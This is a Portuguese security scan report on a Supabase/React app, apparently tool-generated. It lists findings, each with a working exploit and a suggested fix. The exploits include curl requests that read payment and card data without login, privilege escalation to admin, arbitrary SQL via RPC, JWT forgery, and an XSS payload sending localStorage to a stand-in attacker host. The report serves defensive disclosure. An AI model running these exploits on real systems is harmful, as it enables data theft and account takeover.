# Varredura de segurança · app · 2026-12-01

Gerado em 2026-12-01 13:09:29 pela varredura-seguranca v1.0.0. Somente leitura: nada foi alterado no banco nem no código.

| Severidade | Qtde |
|---|---|
| 🔴 CRÍTICA | 21 |
| 🟠 ALTA | 13 |
| 🟡 MÉDIA | 6 |
| 🔵 BAIXA | 3 |
| ⚪ INFO | 2 |

🔴 **Há falha crítica explorável. Corrija hoje.**

## Cobertura

| Módulo | Situação |
|---|---|
| Banco (RLS, policies, grants, SECURITY DEFINER, views, storage, isolamento, escalada) | ✅ 24 achado(s) · isolamento provado com 2 usuários |
| Edge functions e Auth (verify_jwt, claims, HMAC, CORS, IDOR) | ✅ 4 achado(s) · 3 função(ões) |
| Segredos (repo, histórico git, bundle) | ✅ 6 achado(s) |
| Web (headers, CSP, Vercel, prova externa REST) | ✅ 2 achado(s) · sem APP_URL (só vercel.json) |
| Dependências (CVEs) | ✅ 2 achado(s) |
| Front React (OWASP Top 10) | ✅ 5 achado(s) · 3 arquivo(s) |
| Configuração do Claude Code | ✅ 2 achado(s) |

## Corrigir primeiro (crítica e alta)

### 1. 🔴 [CRÍTICA] Service role no front em src/lib/supabase.ts

- **ID:** `0b494e80b1` · **Categoria:** front · **OWASP:** A02/A07 Falha de autenticação · **Objeto:** `src/lib/supabase.ts:4`
- **O que é:** createClient do Supabase com a service role no código do front: ignora todo o RLS para quem abrir o DevTools.

**Exploit reproduzível**

```bash
DevTools > Sources > procure "service_role": acesso total ao banco.
```

**Correção sugerida**

```sql
Rotacione a chave, use só a anon/publishable key no front e mova a operação para edge function.
```

### 2. 🔴 [CRÍTICA] Segredo no repositório: .env:3

- **ID:** `b396a41cf6` · **Categoria:** segredos · **OWASP:** A02 · **Objeto:** `.env:3 :: jwt`
- **O que é:** JWT service_role do Supabase (ignora todo o RLS): eyJhbGci…(218 chars)

**Exploit reproduzível**

```bash
git grep -n "eyJhbG"   # qualquer um com acesso ao repo usa a chave
```

**Correção sugerida**

```sql
1) ROTACIONE a chave no painel do provedor (apagar do código não basta).
2) Mova para variável de ambiente do servidor/edge function (supabase secrets set NOME=...).
3) Limpe o histórico (git filter-repo) se o repo for ou já foi público.
```

### 3. 🔴 [CRÍTICA] Segredo no repositório: .env:2

- **ID:** `f2fb920bc7` · **Categoria:** segredos · **OWASP:** A02 · **Objeto:** `.env:2 :: openai`
- **O que é:** Chave da OpenAI: sk-proj-…(56 chars)

**Exploit reproduzível**

```bash
git grep -n "sk-pro"   # qualquer um com acesso ao repo usa a chave
```

**Correção sugerida**

```sql
1) ROTACIONE a chave no painel do provedor (apagar do código não basta).
2) Mova para variável de ambiente do servidor/edge function (supabase secrets set NOME=...).
3) Limpe o histórico (git filter-repo) se o repo for ou já foi público.
```

### 4. 🔴 [CRÍTICA] Segredo no repositório: .mcp.json:1

- **ID:** `ddcb2ac375` · **Categoria:** segredos · **OWASP:** A02 · **Objeto:** `.mcp.json:1 :: openai`
- **O que é:** Chave da OpenAI: sk-proj-…(56 chars)

**Exploit reproduzível**

```bash
git grep -n "sk-pro"   # qualquer um com acesso ao repo usa a chave
```

**Correção sugerida**

```sql
1) ROTACIONE a chave no painel do provedor (apagar do código não basta).
2) Mova para variável de ambiente do servidor/edge function (supabase secrets set NOME=...).
3) Limpe o histórico (git filter-repo) se o repo for ou já foi público.
```

### 5. 🔴 [CRÍTICA] Segredo no repositório: src/lib/supabase.ts:3

- **ID:** `e44d789542` · **Categoria:** segredos · **OWASP:** A02 · **Objeto:** `src/lib/supabase.ts:3 :: jwt`
- **O que é:** JWT service_role do Supabase (ignora todo o RLS): eyJhbGci…(218 chars)

**Exploit reproduzível**

```bash
git grep -n "eyJhbG"   # qualquer um com acesso ao repo usa a chave
```

**Correção sugerida**

```sql
1) ROTACIONE a chave no painel do provedor (apagar do código não basta).
2) Mova para variável de ambiente do servidor/edge function (supabase secrets set NOME=...).
3) Limpe o histórico (git filter-repo) se o repo for ou já foi público.
```

### 6. 🔴 [CRÍTICA] Tabela public.payments sem RLS, aberta pela API

- **ID:** `a56a713df7` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.payments`
- **O que é:** RLS desligado. anon: select=t insert=t update=t delete=t. authenticated: select=t insert=t update=t delete=t.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/payments?select=*&limit=5" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
# devolve as linhas. Escrita também passa se anon tiver INSERT/UPDATE/DELETE.
# No banco:
begin;
  set local role anon;
  select set_config('request.jwt.claims', '{"role":"anon"}', true);
  select count(*) from public.payments;
rollback;
```

**Correção sugerida**

```sql
alter table public.payments enable row level security;
-- crie as policies mínimas (ex.: dono da linha):
create policy "dono lê" on public.payments for select to authenticated using (user_id = (select auth.uid()));
-- se a tabela não deve ir para a API:
revoke all on public.payments from anon, authenticated;
```

### 7. 🔴 [CRÍTICA] PROVADO: sem login, a anon key lê public.payments

- **ID:** `07ca627c8f` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.payments`
- **O que é:** PROVADO: sem login, a anon key lê 1 linha(s). Colunas pessoais/sensíveis expostas: valor, cpf, card_number.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/payments?select=*&limit=5" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
begin;
  set local role anon;
  select set_config('request.jwt.claims', '{"role":"anon"}', true);
  select * from public.payments limit 5;
rollback;
```

**Correção sugerida**

```sql
-- se não é conteúdo público:
revoke select on public.payments from anon;
-- e/ou troque a policy por uma que exija login e dono/tenant.
-- se é público de propósito, liste em VARREDURA_TABELAS_PUBLICAS.
```

### 8. 🔴 [CRÍTICA] PROVADO: sem login, a anon key lê public.integrations

- **ID:** `25b5a4af51` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.integrations`
- **O que é:** PROVADO: sem login, a anon key lê 1 linha(s). Colunas pessoais/sensíveis expostas: api_key.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/integrations?select=*&limit=5" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
begin;
  set local role anon;
  select set_config('request.jwt.claims', '{"role":"anon"}', true);
  select * from public.integrations limit 5;
rollback;
```

**Correção sugerida**

```sql
-- se não é conteúdo público:
revoke select on public.integrations from anon;
-- e/ou troque a policy por uma que exija login e dono/tenant.
-- se é público de propósito, liste em VARREDURA_TABELAS_PUBLICAS.
```

### 9. 🔴 [CRÍTICA] PROVADO: sem login, a anon key lê public.leads_resumo

- **ID:** `117f98187f` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.leads_resumo`
- **O que é:** PROVADO: sem login, a anon key lê 2 linha(s). Colunas pessoais/sensíveis expostas: nome, email.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/leads_resumo?select=*&limit=5" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
begin;
  set local role anon;
  select set_config('request.jwt.claims', '{"role":"anon"}', true);
  select * from public.leads_resumo limit 5;
rollback;
```

**Correção sugerida**

```sql
-- se não é conteúdo público:
revoke select on public.leads_resumo from anon;
-- e/ou troque a policy por uma que exija login e dono/tenant.
-- se é público de propósito, liste em VARREDURA_TABELAS_PUBLICAS.
```

### 10. 🔴 [CRÍTICA] PROVADO: um cliente lê dados de outro em public.leads

- **ID:** `51a942b934` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.leads`
- **O que é:** PROVADO: logado como o usuário 11111111-1111-1111-1111-111111111111, a consulta devolve linhas de 2 valores diferentes de org_id (2 linhas). Um cliente enxerga dado de outro.

**Exploit reproduzível**

```bash
begin;
  set local role authenticated;
  select set_config('request.jwt.claims', '{"sub":"11111111-1111-1111-1111-111111111111","role":"authenticated"}', true);
  select org_id, count(*) from public.leads group by 1;  -- mais de um org_id
rollback;
# pela API, com o token do usuário A:
curl -s "$SUPABASE_URL/rest/v1/leads?select=org_id&limit=50" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A"
```

**Correção sugerida**

```sql
-- toda policy de public.leads precisa filtrar pelo tenant do usuário:
create or replace function public.minhas_orgs() returns setof uuid language sql stable security definer set search_path = '' as $$
  select org_id from public.members where user_id = (select auth.uid()) $$;
revoke execute on function public.minhas_orgs() from public, anon;
-- e em cada policy: using (org_id in (select public.minhas_orgs()))
```

### 11. 🔴 [CRÍTICA] PROVADO: um cliente lê dados de outro em public.leads_resumo

- **ID:** `240fff35f6` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.leads_resumo`
- **O que é:** PROVADO: logado como o usuário 11111111-1111-1111-1111-111111111111, a consulta devolve linhas de 2 valores diferentes de org_id (2 linhas). Um cliente enxerga dado de outro.

**Exploit reproduzível**

```bash
begin;
  set local role authenticated;
  select set_config('request.jwt.claims', '{"sub":"11111111-1111-1111-1111-111111111111","role":"authenticated"}', true);
  select org_id, count(*) from public.leads_resumo group by 1;  -- mais de um org_id
rollback;
# pela API, com o token do usuário A:
curl -s "$SUPABASE_URL/rest/v1/leads_resumo?select=org_id&limit=50" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A"
```

**Correção sugerida**

```sql
-- toda policy de public.leads_resumo precisa filtrar pelo tenant do usuário:
create or replace function public.minhas_orgs() returns setof uuid language sql stable security definer set search_path = '' as $$
  select org_id from public.members where user_id = (select auth.uid()) $$;
revoke execute on function public.minhas_orgs() from public, anon;
-- e em cada policy: using (org_id in (select public.minhas_orgs()))
```

### 12. 🔴 [CRÍTICA] Escalada: usuário se insere como admin/membro em public.members

- **ID:** `ea19b509c8` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.members :: membro se cadastra`
- **O que é:** Tabela de papéis/permissões com INSERT/UPDATE para authenticated e check=((user_id = auth.uid()) ). O usuário se insere como admin ou entra em outro tenant.

**Exploit reproduzível**

```bash
curl -s -X POST "$SUPABASE_URL/rest/v1/members" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A" \
  -H "Content-Type: application/json" -d '{"user_id":"<meu-uuid>","org_id":"<org-de-outro-cliente>","role":"owner"}'
begin;
  set local role authenticated;
  select set_config('request.jwt.claims', '{"sub":"<uuid-do-usuario-A>","role":"authenticated"}', true);
  insert into public.members (user_id, org_id, role) values (auth.uid(), '<org-alheia>', 'owner') returning *;
rollback;
```

**Correção sugerida**

```sql
drop policy if exists "membro se cadastra" on public.members;
-- entrada em org só por convite/edge function com service role, ou:
create policy "admin da org adiciona" on public.members for insert to authenticated
  with check (public.is_org_admin(org_id));  -- função security definer com search_path fixo
```

### 13. 🔴 [CRÍTICA] Escalada de privilégio: usuário altera is_admin em public.profiles

- **ID:** `d8b5a974f7` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.profiles.is_admin`
- **O que é:** authenticated tem UPDATE na coluna "is_admin" e a policy de UPDATE (perfil próprio) não trava essa coluna. O usuário edita o próprio registro e se dá mais poder.

**Exploit reproduzível**

```bash
curl -s -X PATCH "$SUPABASE_URL/rest/v1/profiles?id=eq.<meu-uuid>" -H "apikey: $ANON_KEY" \
  -H "Authorization: Bearer $JWT_A" -H "Content-Type: application/json" -d '{"is_admin": true}'
# homologação, sem gravar:
begin;
  set local role authenticated;
  select set_config('request.jwt.claims', '{"sub":"<uuid-do-usuario-A>","role":"authenticated"}', true);
  update public.profiles set is_admin = is_admin where id = auth.uid() returning id;  -- 1 linha = aceito
rollback;
```

**Correção sugerida**

```sql
-- tire o privilégio de coluna e conceda só as colunas editáveis:
revoke update on public.profiles from authenticated;
grant update (nome /* , demais colunas editáveis */) on public.profiles to authenticated;
-- melhor ainda: mova "is_admin" para uma tabela de papéis que só o backend escreve.
```

### 14. 🔴 [CRÍTICA] Policy de public.admin_logs confia em user_metadata (editável pelo usuário)

- **ID:** `cd8f43cd95` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.admin_logs :: só admin`
- **O que é:** A policy lê user_metadata/raw_user_meta_data, que o próprio usuário altera pelo SDK. Qualquer um vira admin/troca de tenant.

**Exploit reproduzível**

```bash
// no console do navegador, logado como usuário comum:
await supabase.auth.updateUser({ data: { role: 'admin' } });
await supabase.auth.refreshSession();
// agora as policies que leem user_metadata tratam você como admin
```

**Correção sugerida**

```sql
-- use app_metadata (só o servidor altera) ou uma tabela de papéis com função security definer:
alter policy "só admin" on public.admin_logs using ((auth.jwt() -> 'app_metadata' ->> 'role') = 'admin');
```

### 15. 🔴 [CRÍTICA] SQL arbitrário via RPC exec_sql

- **ID:** `0895aaac97` · **Categoria:** banco · **OWASP:** A03 · **Objeto:** `public.exec_sql(q text)`
- **O que é:** Função plpgsql com EXECUTE de texto e parâmetro text, executável por anon=t authenticated=t, security definer=t. Quem chama /rpc/exec_sql roda SQL arbitrário.

**Exploit reproduzível**

```bash
curl -s -X POST "$SUPABASE_URL/rest/v1/rpc/exec_sql" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \
  -H "Content-Type: application/json" -d '{"q":"select 1"}'   # troque por qualquer SQL
```

**Correção sugerida**

```sql
drop function if exists public.exec_sql(q text);
-- nunca exponha EXECUTE de texto vindo do cliente. Faça funções específicas, com parâmetros tipados.
```

### 16. 🔴 [CRÍTICA] Edge function admin-acao aberta para qualquer um

- **ID:** `cdaaf0e69e` · **Categoria:** edge · **OWASP:** A01/A07 · **Objeto:** `edge:admin-acao`
- **O que é:** verify_jwt=false, o código não valida JWT, assinatura nem segredo, e usa a service role. Qualquer pessoa com a URL executa.

**Exploit reproduzível**

```bash
curl -s -X POST "$SUPABASE_URL/functions/v1/admin-acao" -H "Content-Type: application/json" -d '{}'   # sem token nenhum
```

**Correção sugerida**

```sql
# supabase/config.toml
[functions.admin-acao]
verify_jwt = true
# e no código: const { data: { user } } = await supabase.auth.getUser(req.headers.get('Authorization')!.replace('Bearer ', ''))
# se for webhook: valide a assinatura HMAC do provedor.
```

### 17. 🔴 [CRÍTICA] Edge function webhook-pagamento aberta para qualquer um

- **ID:** `fb72c8d2b2` · **Categoria:** edge · **OWASP:** A01/A07 · **Objeto:** `edge:webhook-pagamento`
- **O que é:** verify_jwt=false, o código não valida JWT, assinatura nem segredo, e usa a service role. Qualquer pessoa com a URL executa.

**Exploit reproduzível**

```bash
curl -s -X POST "$SUPABASE_URL/functions/v1/webhook-pagamento" -H "Content-Type: application/json" -d '{}'   # sem token nenhum
```

**Correção sugerida**

```sql
# supabase/config.toml
[functions.webhook-pagamento]
verify_jwt = true
# e no código: const { data: { user } } = await supabase.auth.getUser(req.headers.get('Authorization')!.replace('Bearer ', ''))
# se for webhook: valide a assinatura HMAC do provedor.
```

### 18. 🔴 [CRÍTICA] View public.leads_resumo ignora o RLS (sem security_invoker)

- **ID:** `54ade278f5` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.leads_resumo`
- **O que é:** View roda com os privilégios do dono (sem security_invoker) e ignora o RLS das tabelas de baixo. anon lê=t, authenticated lê=t.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/leads_resumo?select=*&limit=5" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
# a view devolve linhas que o RLS da tabela de baixo esconderia
```

**Correção sugerida**

```sql
alter view public.leads_resumo set (security_invoker = true);
```

### 19. 🔴 [CRÍTICA] Coluna sensível api_key legível em public.integrations

- **ID:** `130fa13732` · **Categoria:** banco · **OWASP:** A02 · **Objeto:** `public.integrations.api_key`
- **O que é:** Coluna sensível legível pela API (anon=t, authenticated=t, rls=t). Confirme se a policy filtra ou tire a coluna da API.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/integrations?select=api_key&limit=5" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
```

**Correção sugerida**

```sql
revoke select (api_key) on public.integrations from anon, authenticated;
-- ou: revoke select on public.integrations from anon, authenticated; grant select (id, /* colunas públicas */) on public.integrations to authenticated;
-- segredo de integração: guarde no Vault (vault.create_secret) e leia só em edge function.
```

### 20. 🔴 [CRÍTICA] Coluna sensível card_number legível em public.payments

- **ID:** `f61041e838` · **Categoria:** banco · **OWASP:** A02 · **Objeto:** `public.payments.card_number`
- **O que é:** Coluna sensível legível pela API (anon=t, authenticated=t, rls=f). Confirme se a policy filtra ou tire a coluna da API.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/payments?select=card_number&limit=5" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
```

**Correção sugerida**

```sql
revoke select (card_number) on public.payments from anon, authenticated;
-- ou: revoke select on public.payments from anon, authenticated; grant select (id, /* colunas públicas */) on public.payments to authenticated;
-- segredo de integração: guarde no Vault (vault.create_secret) e leia só em edge function.
```

### 21. 🔴 [CRÍTICA] Coluna sensível cpf legível em public.payments

- **ID:** `c2ce73e351` · **Categoria:** banco · **OWASP:** A02 · **Objeto:** `public.payments.cpf`
- **O que é:** Coluna sensível legível pela API (anon=t, authenticated=t, rls=f). Confirme se a policy filtra ou tire a coluna da API.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/payments?select=cpf&limit=5" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
```

**Correção sugerida**

```sql
revoke select (cpf) on public.payments from anon, authenticated;
-- ou: revoke select on public.payments from anon, authenticated; grant select (id, /* colunas públicas */) on public.payments to authenticated;
-- segredo de integração: guarde no Vault (vault.create_secret) e leia só em edge function.
```

### 22. 🟠 [ALTA] Policy "integrações públicas" libera public.integrations para qualquer pessoa

- **ID:** `9340844a6f` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.integrations :: integrações públicas`
- **O que é:** cmd=SELECT roles=public using=(true) check=(): qualquer pessoa, sem login, lê todas as linhas.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/integrations?select=*&limit=5" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
begin;
  set local role anon;
  select set_config('request.jwt.claims', '{"role":"anon"}', true);
  select * from public.integrations limit 5;
rollback;
```

**Correção sugerida**

```sql
drop policy if exists "integrações públicas" on public.integrations;
create policy "integrações públicas" on public.integrations for select to authenticated
  using (user_id = (select auth.uid()));  -- ou o filtro de tenant correto
```

### 23. 🟠 [ALTA] Função SECURITY DEFINER email_do_usuario chamável pela API

- **ID:** `68933c20c3` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.email_do_usuario(uid uuid)`
- **O que é:** SECURITY DEFINER roda como postgres e ignora RLS. Executável por anon=t authenticated=t. search_path fixo=f. Confere identidade no corpo=f.

**Exploit reproduzível**

```bash
curl -s -X POST "$SUPABASE_URL/rest/v1/rpc/email_do_usuario" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \
  -H "Content-Type: application/json" -d '{}'
```

**Correção sugerida**

```sql
revoke execute on function public.email_do_usuario(uid uuid) from public, anon;
-- se precisa ser pública: confira auth.uid() no corpo e fixe o search_path:
alter function public.email_do_usuario(uid uuid) set search_path = '';
-- antes de revogar: grep -rn "rpc('email_do_usuario'" src/  (a tela chama antes do login?)
```

### 24. 🟠 [ALTA] Função SECURITY DEFINER exec_sql chamável pela API

- **ID:** `7017689e22` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.exec_sql(q text)`
- **O que é:** SECURITY DEFINER roda como postgres e ignora RLS. Executável por anon=t authenticated=t. search_path fixo=f. Confere identidade no corpo=f.

**Exploit reproduzível**

```bash
curl -s -X POST "$SUPABASE_URL/rest/v1/rpc/exec_sql" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \
  -H "Content-Type: application/json" -d '{}'
```

**Correção sugerida**

```sql
revoke execute on function public.exec_sql(q text) from public, anon;
-- se precisa ser pública: confira auth.uid() no corpo e fixe o search_path:
alter function public.exec_sql(q text) set search_path = '';
-- antes de revogar: grep -rn "rpc('exec_sql'" src/  (a tela chama antes do login?)
```

### 25. 🟠 [ALTA] Storage: policy "upload documentos" não amarra o dono

- **ID:** `ed9f5df8c2` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `storage.objects :: upload documentos`
- **O que é:** cmd=INSERT roles=authenticated using=() check=((bucket_id = 'documentos'::text)): não amarra auth.uid() ao owner nem à pasta do usuário.

**Exploit reproduzível**

```bash
// logado como usuário A, sobrescreva/apague arquivo de outro usuário:
await supabase.storage.from('<bucket>').upload('<pasta-do-usuario-B>/arquivo.pdf', file, { upsert: true })
```

**Correção sugerida**

```sql
drop policy if exists "upload documentos" on storage.objects;
create policy "upload documentos" on storage.objects for insert to authenticated
  with check (bucket_id = '<bucket>' and (storage.foldername(name))[1] = (select auth.uid())::text);
```

### 26. 🟠 [ALTA] Isolamento: policy de public.leads não filtra org_id

- **ID:** `1d34bc759c` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.leads :: leads logados`
- **O que é:** A tabela tem a coluna de tenant "org_id", mas a policy SELECT (using=true) não usa essa coluna nem uma função de pertencimento. Um cliente pode ver dado de outro.

**Exploit reproduzível**

```bash
curl -s "$SUPABASE_URL/rest/v1/leads?select=org_id,*&limit=20" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $JWT_A"
# aparecem linhas de outros org_id
begin;
  set local role authenticated;
  select set_config('request.jwt.claims', '{"sub":"<uuid-do-usuario-A>","role":"authenticated"}', true);
  select org_id, count(*) from public.leads group by 1;
rollback;
```

**Correção sugerida**

```sql
drop policy if exists "leads logados" on public.leads;
create policy "leads logados" on public.leads for select to authenticated
  using (org_id in (select org_id from public.members where user_id = (select auth.uid())));
```

### 27. 🟠 [ALTA] Credencial escrita no .mcp.json

- **ID:** `d6b9f9ac0a` · **Categoria:** claude-code · **OWASP:** A02 · **Objeto:** `.mcp.json :: openai`
- **O que é:** Servidor MCP "openai" com credencial escrita direto no arquivo (OPENAI_API_KEY) e o arquivo está no git. Use ${VAR} do ambiente.

**Exploit reproduzível**

```bash
Quem clona o repo usa a credencial.
```

**Correção sugerida**

```sql
Troque o valor por "${NOME_DA_VAR}" e defina no ambiente; rotacione a credencial.
```

### 28. 🟠 [ALTA] Dependência vulnerável: axios

- **ID:** `003992b021` · **Categoria:** dependencias · **OWASP:** A06 · **Objeto:** `package-lock.json :: axios@<=0.32.0`
- **O que é:** axios (direta): Axios Cross-Site Request Forgery Vulnerability; axios Inefficient Regular Expression Complexity vulnerability; axios Requests Vulnerable To Possible SSRF and Credential Leakage via Absolute URL. GHSA-wf5p-g6vw-rhxx, GHSA-cph5-m8f7-6c5x, GHSA-jr5f-v2jv-69x6, GHSA-3p68-rc4w-qgx5. Correção disponível: axios@0.21.4.

**Exploit reproduzível**

```bash
npm audit --omit=dev | grep -A5 "axios"   # detalhes e prova de conceito nos links do advisory
```

**Correção sugerida**

```sql
npm install axios@latest   # ou npm audit fix; teste o build antes de publicar
```

### 29. 🟠 [ALTA] Dependência vulnerável: lodash

- **ID:** `1a4a7af588` · **Categoria:** dependencias · **OWASP:** A06 · **Objeto:** `package-lock.json :: lodash@<=4.17.23`
- **O que é:** lodash (direta): Command Injection in lodash; Prototype Pollution in lodash; Regular Expression Denial of Service (ReDoS) in lodash. GHSA-35jh-r3h4-6jhm, GHSA-p6mc-m468-83gw, GHSA-29mw-wpgm-hmr9, GHSA-r5fr-rjxr-66jc. Correção disponível: lodash@4.18.1.

**Exploit reproduzível**

```bash
npm audit --omit=dev | grep -A5 "lodash"   # detalhes e prova de conceito nos links do advisory
```

**Correção sugerida**

```sql
npm install lodash@latest   # ou npm audit fix; teste o build antes de publicar
```

### 30. 🟠 [ALTA] IDOR na edge function admin-acao (identidade vem do corpo)

- **ID:** `b9fc07dcb7` · **Categoria:** edge · **OWASP:** A01 · **Objeto:** `edge:admin-acao`
- **O que é:** Usa a service role (ignora RLS) e pega user_id/tenant/role do corpo da requisição (supabase/functions/admin-acao/index.ts:5). O chamador age em nome de outro usuário/cliente.

**Exploit reproduzível**

```bash
curl -s -X POST "$SUPABASE_URL/functions/v1/admin-acao" -H "Authorization: Bearer $JWT_A" \
  -H "Content-Type: application/json" -d '{"user_id":"<uuid-da-vitima>"}'
```

**Correção sugerida**

```sql
// nunca confie em user_id/org_id do corpo com service role:
const { data: { user } } = await supabase.auth.getUser(token);
const userId = user.id;  // e confira o pertencimento à org antes de agir
```

### 31. 🟠 [ALTA] Edge function minha-conta lê o JWT sem validar a assinatura

- **ID:** `01c7c92167` · **Categoria:** edge · **OWASP:** A07 · **Objeto:** `edge:minha-conta`
- **O que é:** Lê as claims do JWT decodificando o base64 sem validar a assinatura (supabase/functions/minha-conta/index.ts:4). Um token forjado passa.

**Exploit reproduzível**

```bash
# monte um JWT com qualquer "sub"/"role" e assinatura falsa:
TOKEN="$(printf '{"alg":"HS256"}' | base64 | tr -d '=').$(printf '{"sub":"<uuid-da-vitima>","role":"authenticated"}' | base64 | tr -d '=').x"
curl -s -X POST "$SUPABASE_URL/functions/v1/minha-conta" -H "Authorization: Bearer $TOKEN" -d '{}'
```

**Correção sugerida**

```sql
// valide: const { data, error } = await supabase.auth.getClaims(token)  (ou getUser(token)), e use data.claims.sub
```

### 32. 🟠 [ALTA] XSS: dangerouslySetInnerHTML em src/components/Comentario.tsx

- **ID:** `ea550906b3` · **Categoria:** front · **OWASP:** A03 Injeção (XSS) · **Objeto:** `src/components/Comentario.tsx:2`
- **O que é:** dangerouslySetInnerHTML com conteúdo dinâmico e sem DOMPurify no arquivo: XSS rouba a sessão do Supabase guardada no localStorage.

**Exploit reproduzível**

```bash
Grave no campo que alimenta esse HTML: <img src=x onerror="fetch('https://atacante.example/?s='+btoa(JSON.stringify(localStorage)))">
```

**Correção sugerida**

```sql
import DOMPurify from 'dompurify';
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />
```

### 33. 🟠 [ALTA] Variável pública com nome de segredo: VITE_OPENAI_API_KEY

- **ID:** `3827358e3a` · **Categoria:** segredos · **OWASP:** A02 · **Objeto:** `.env:2 :: VITE_OPENAI_API_KEY`
- **O que é:** A variável VITE_OPENAI_API_KEY tem prefixo público: o bundler (Vite/Next) embute o valor no JavaScript do navegador.

**Exploit reproduzível**

```bash
Abra o site, DevTools > Sources, procure o nome/valor: está no bundle.
```

**Correção sugerida**

```sql
Renomeie sem o prefixo público, mova o uso para edge function e rotacione o valor.
```

### 34. 🟠 [ALTA] Arquivo .env versionado com segredos

- **ID:** `4df47296b6` · **Categoria:** segredos · **OWASP:** A02 · **Objeto:** `.env`
- **O que é:** Arquivo .env está no git com 1 variável(is) com nome de segredo: SUPABASE_SERVICE_ROLE_KEY.

**Exploit reproduzível**

```bash
git show HEAD:.env
```

**Correção sugerida**

```sql
git rm --cached .env && echo ".env" >> .gitignore
# e rotacione as chaves privadas que estavam nele.
# ATENÇÃO (Lovable): o build do Lovable lê o .env do repo; mantenha nele só as VITE_ públicas.
```

## Média

### 35. 🟡 [MÉDIA] Bucket público: documentos

- **ID:** `662745eaf4` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `storage.buckets.documentos`
- **O que é:** Bucket público: todo arquivo é baixável por URL sem login. Limite de tamanho=nenhum, tipos permitidos=todos.

**Exploit reproduzível**

```bash
curl -sI "$SUPABASE_URL/storage/v1/object/public/documentos/<caminho-do-arquivo>"   # 200 sem login
```

**Correção sugerida**

```sql
update storage.buckets set public = false where id = 'documentos';
-- e sirva arquivos com createSignedUrl() (link que expira).
```

### 36. 🟡 [MÉDIA] Função email_do_usuario sem search_path fixo

- **ID:** `b867f6e142` · **Categoria:** banco · **OWASP:** A05 · **Objeto:** `public.email_do_usuario`
- **O que é:** Função sem SET search_path: um objeto homônimo em outro schema pode ser executado no lugar (sequestro).

**Exploit reproduzível**

```bash
Quem consegue criar objeto em um schema do search_path cria uma função/tabela homônima que a função executa com os privilégios do dono.
```

**Correção sugerida**

```sql
alter function public.email_do_usuario set search_path = '';  -- e qualifique os nomes (public.tabela)
```

### 37. 🟡 [MÉDIA] Função exec_sql sem search_path fixo

- **ID:** `7869a91509` · **Categoria:** banco · **OWASP:** A05 · **Objeto:** `public.exec_sql`
- **O que é:** Função sem SET search_path: um objeto homônimo em outro schema pode ser executado no lugar (sequestro).

**Exploit reproduzível**

```bash
Quem consegue criar objeto em um schema do search_path cria uma função/tabela homônima que a função executa com os privilégios do dono.
```

**Correção sugerida**

```sql
alter function public.exec_sql set search_path = '';  -- e qualifique os nomes (public.tabela)
```

### 38. 🟡 [MÉDIA] Realtime transmite public.payments para anon

- **ID:** `941a4fe9f3` · **Categoria:** banco · **OWASP:** A01 · **Objeto:** `public.payments`
- **O que é:** Tabela publicada no Realtime e legível por anon: mudanças chegam em tempo real a quem assinar o canal.

**Exploit reproduzível**

```bash
// no console de qualquer site:
supabase.channel('x').on('postgres_changes', { event: '*', schema: 'public', table: 'payments' }, console.log).subscribe()
```

**Correção sugerida**

```sql
alter publication supabase_realtime drop table public.payments;  -- ou corrija o RLS (o Realtime respeita RLS)
```

### 39. 🟡 [MÉDIA] Injeção em filtro PostgREST em src/components/Busca.tsx

- **ID:** `85dcfd671e` · **Categoria:** front · **OWASP:** A03 Injeção · **Objeto:** `src/components/Busca.tsx:3`
- **O que é:** Filtro PostgREST montado com template string (.or(`...${x}`)): o usuário injeta condições extras (ex.: ",user_id.neq.0") e amplia a consulta.

**Exploit reproduzível**

```bash
Digite no campo de busca: x,user_id.neq.00000000-0000-0000-0000-000000000000
```

**Correção sugerida**

```sql
// escape a entrada ou use .ilike('coluna', `%${termo}%`) / .eq(); nunca .or(`...${entrada}`)
```

### 40. 🟡 [MÉDIA] Redirect aberto em src/components/Busca.tsx

